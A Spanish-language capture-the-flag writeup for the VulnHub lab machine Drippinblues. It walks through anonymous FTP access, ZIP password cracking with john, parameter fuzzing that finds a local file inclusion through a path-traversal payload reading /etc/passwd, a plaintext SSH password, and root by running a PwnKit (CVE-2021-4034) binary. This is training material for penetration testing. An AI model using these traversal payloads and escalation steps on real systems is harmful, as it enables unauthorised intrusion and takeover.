# Writeup

## Resumen ejecutivo

La máquina expone tres servicios: FTP (puerto 21, vsftpd 3.0.3, con acceso anónimo habilitado y un archivo `respectmydrip.zip` con permisos de escritura), SSH (puerto 22, OpenSSH 8.2p1) y HTTP (puerto 80, Apache 2.4.41). El vector de acceso inicial parte del FTP: tras descargar `respectmydrip.zip` de forma anónima, se extrae su hash con `zip2john` y se crackea con `john`, revelando dentro un archivo `respectmydrip.txt` con una pista ("just focus on drip") y, sin cracker, un segundo comprimido (`secret.zip`). El sitio web muestra un mensaje de "hackeo" firmado por dos posibles usuarios (`travisscott` y `thugger`), y su `robots.txt` revela las rutas ocultas `/dripisreal.txt` y `/etc/dripispowerful.html`; la primera plantea un acertijo (contar palabras con "n" en una letra de canción y convertirlas a MD5) que no se resuelve directamente, mientras que un fuzzing de parámetros con `ffuf` sobre `index.php` identifica el parámetro `drip`, el cual habilita una inclusión local de archivos (LFI). Usando esta LFI para leer `/etc/dripispowerful.html` se obtiene la contraseña en texto claro `imdrippinbiatch`, que permite acceder por SSH como el usuario `thugger`. En la post-explotación no se encuentran binarios SUID ni tareas cron aprovechables, por lo que se recurre a la explotación de una vulnerabilidad de kernel. La escalada de privilegios se logra mediante `PwnKit` (`CVE-2021-4034`), aprovechando que `pkexec` posee permisos SUID y se encuentra en la versión 0.105, vulnerable, obteniendo así una shell como root. La dificultad **Fácil** asignada responde a que toda la cadena de explotación se basa en técnicas directas: acceso anónimo por FTP, cracking de un ZIP con una wordlist común, una LFI sencilla descubierta por fuzzing de parámetros, y un exploit público y ampliamente documentado para la escalada de privilegios.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| tasiyanci | Drippinblues | Fácil | VulnHub |

## Hosts discovery (descubrimiento de hosts)

```bash
❯ nmap -sn 192.168.0.0/24 | grep "Nmap scan"
Nmap scan report for 192.168.0.1
Nmap scan report for drippingblues (192.168.0.128)
Nmap scan report for navi (192.168.0.131)
```

## Enumeración

```bash
# Nmap 7.99 scan initiated Wed May 13 23:40:11 2026 as: /usr/lib/nmap/nmap -p 21,22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.128
Nmap scan report for drippingblues (192.168.0.128)
Host is up, received arp-response (0.00022s latency).
Scanned at 2026-05-13 23:40:12 -04 for 6s

PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 64 vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rwxrwxrwx    1 0        0             471 Sep 19  2021 respectmydrip.zip [NSE: writeable]
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.0.131
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 9e:bb:af:6f:7d:a7:9d:65:a1:b1:a1:be:91:cd:04:28 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDbxYxQnBJ9rm2bVc4pAXQ3GpeYAIZleaeEqWNA81n2LKLoQj4itDteNsWVGyl+/MLD6cLhH2pG/Do+fyCB0BiYPChOCG1TbIZAD+xyoIwpWaKgGsYboiFRXDZGKSL1tNVU75dXQ15h9mk439nP6/wU/VtQI5DzepZwEm2UptuM47s5SjUThz12oxLiVJEOlpWBvQXqOgE19FcPUiPTTyiLKNxYf3ldsfO2+qqN9huJJaxUWyJIybQL4bI6yEh4IPnvKdfQjFptN3IEPL+bvk72NNNaYlQ/WwX2RpOcRd3Fjwr+iw2k+B8CT7usMylurEfWB6KGCrw6069Xo28/cjVPdbhIlRviJcs8RbXriykLdPY82r1RkaqZj1dW4kBNZNRiZSrFw6ZiorP7Eg56K4kRTzgk9yJo8o9BmTsYkh03DYKiWEHcNQGvmMZ2kCbiEeCyQe9kOsSLBU72qZD9rE2LLf8mTAHQt9ZOzB6uIqL+VIwoFZ7n0T+7oavPfv7k4r0=
|   256 a3:d3:c0:b4:c5:f9:c0:6c:e5:47:64:fe:91:c5:cd:c0 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDF04+r2o37rJylEzUuHRQoRjOdCMM3gWNlZ2lyYMEp5n0O5Z/5BarHCUCOhFR2MxnQ9CZzfpEYweDjqXwlFeZc=
|   256 4c:84:da:5a:ff:04:b9:b5:5c:5a:be:21:b6:0e:45:73 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH0x+9idurkyzJIrzQLE/+qOMwrGuXdg/5rBaw8WAqWl
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-robots.txt: 2 disallowed entries 
|_/dripisreal.txt /etc/dripispowerful.html
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: B4:8C:9D:DB:51:E5 (AzureWave Technology)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed May 13 23:40:18 2026 -- 1 IP address (1 host up) scanned in 6.93 seconds

```

| Vector | Servicio (Puerto) | Versión             | Qué permite                                     | Qué intentar             | Notas |
| ------ | ----------------- | ------------------- | -------------------------------------------------- | ---------------------------- | ----- |
| 1      | ftp (21)          | vsftpd 3.0.3        | Subida y descarga de archivos hacia la máquina     | Acceso anónimo permitido    |       |
| 2      | ssh (22)          | OpenSSH 8.2p1       | Acceso autenticado a la máquina                    | Buscar credenciales          |       |
| 3      | http (80)         | Apache httpd 2.4.41 | Gran abanico de vulnerabilidades web                |                               |       |

### FTP

Lo primero que hice fue acceder al servicio FTP para descargar el archivo comprimido que se pudo ver en el escaneo de Nmap

```bash
❯ ftp $ip
Connected to 192.168.0.128.
220 (vsFTPd 3.0.3)
Name (192.168.0.128:tomas): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||24070|)
150 Here comes the directory listing.
-rwxrwxrwx    1 0        0             471 Sep 19  2021 respectmydrip.zip
226 Directory send OK.
ftp> get respectmydrip.zip
local: respectmydrip.zip remote: respectmydrip.zip
229 Entering Extended Passive Mode (|||7349|)
150 Opening BINARY mode data connection for respectmydrip.zip (471 bytes).
100% |*************************************************************************************************************************************************|   471       14.48 MiB/s    00:00 ETA
226 Transfer complete.
471 bytes received in 00:00 (1.32 MiB/s)
ftp> 
```

El archivo `respectmydrip.zip` tenía contraseña, así que con `zip2john` extraje el hash y procedí a crackearlo

```bash
❯ zip2john respectmydrip.zip > hash.txt
❯ john -w:/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
072528035        (respectmydrip.zip/respectmydrip.txt)     
1g 0:00:00:13 DONE (2026-05-13 23:51) 0.07627g/s 1062Kp/s 1062Kc/s 1062KC/s 072551108..071393737
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

Este comprimido contenía un archivo `respectmydrip.txt` que dice lo siguiente: **just focus on "drip"**
Aparte de esto, hay otro archivo comprimido llamado `secret.zip`, el cual igualmente tenía contraseña, pero no fue posible crackearla

### HTTP

Al acceder a la web nos topamos con este mensaje:

```
driftingblues is hacked again so it's now called drippingblues. :D hahaha  
by  
travisscott & thugger
```

Esto nos da 2 posibles nombres de usuario:
- `travisscott`
- `thugger`

Al hacer una enumeración de archivos y directorios con gobuster, solo se descubrieron el archivo `index.php` y `robots.txt`, el cual contiene lo siguiente:

```
User-agent: *
Disallow: /dripisreal.txt
Disallow: /etc/dripispowerful.html
```

Dentro de `/dripisreal.txt` vemos lo siguiente:

```
hello dear hacker wannabe,
go for this lyrics:
https://www.azlyrics.com/lyrics/youngthug/constantlyhating.html
count the n words and put them side by side then md5sum it
ie, hellohellohellohello >> md5sum hellohellohellohello
it's the password of ssh
```

Esto nos indica que debemos contar todas las palabras con "n" y transformarlas a MD5 para conseguir la contraseña de SSH, pero al probar de diferentes formas no consigo resultados positivos

Aparte de eso no podemos ver el archivo `/etc/dripispowerful.html` que parece igualmente tener información importante.
Lo que pruebo ahora es fuzzear parámetros hacia el archivo `index.php`

```bash
❯ ffuf -u "http://192.168.0.128/index.php?FUZZ=../../../../../../etc/passwd" -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-big.txt -fs 138 
________________________________________________

 :: Method           : GET
 :: URL              : http://192.168.0.128/index.php?FUZZ=../../../../../../etc/passwd
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-big.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 138
________________________________________________

drip [Status: 200, Size: 3032, Words: 50, Lines: 58, Duration: 108ms]
```

A través del fuzzing fuimos capaces de determinar un parámetro que nos permite leer archivos.
Si ahora verificamos `/etc/dripispowerful.html` podemos ver lo siguiente:

```
password is:
imdrippinbiatch
```

## Explotación

Si probamos esa credencial en SSH, podremos acceder como `thugger`

```bash
thugger@drippingblues:/tmp$ whoami ; hostname ; id
thugger
drippingblues
uid=1001(thugger) gid=1001(thugger) groups=1001(thugger)
```

## Post Explotación

Luego de buscar un rato por binarios SUID, tareas cron, etc., no encontré nada, por lo que recurrí a explotar vulnerabilidades de kernel

## Escalada de privilegios

Para eso recurrí a `PwnKit`, ya que `pkexec` tiene permisos SUID y versión 0.105

```bash
thugger@drippingblues:/tmp$ ./PwnKit 
root@drippingblues:/tmp# whoami ; hostname ; id
root
drippingblues
uid=0(root) gid=0(root) groups=0(root),1001(thugger)
```
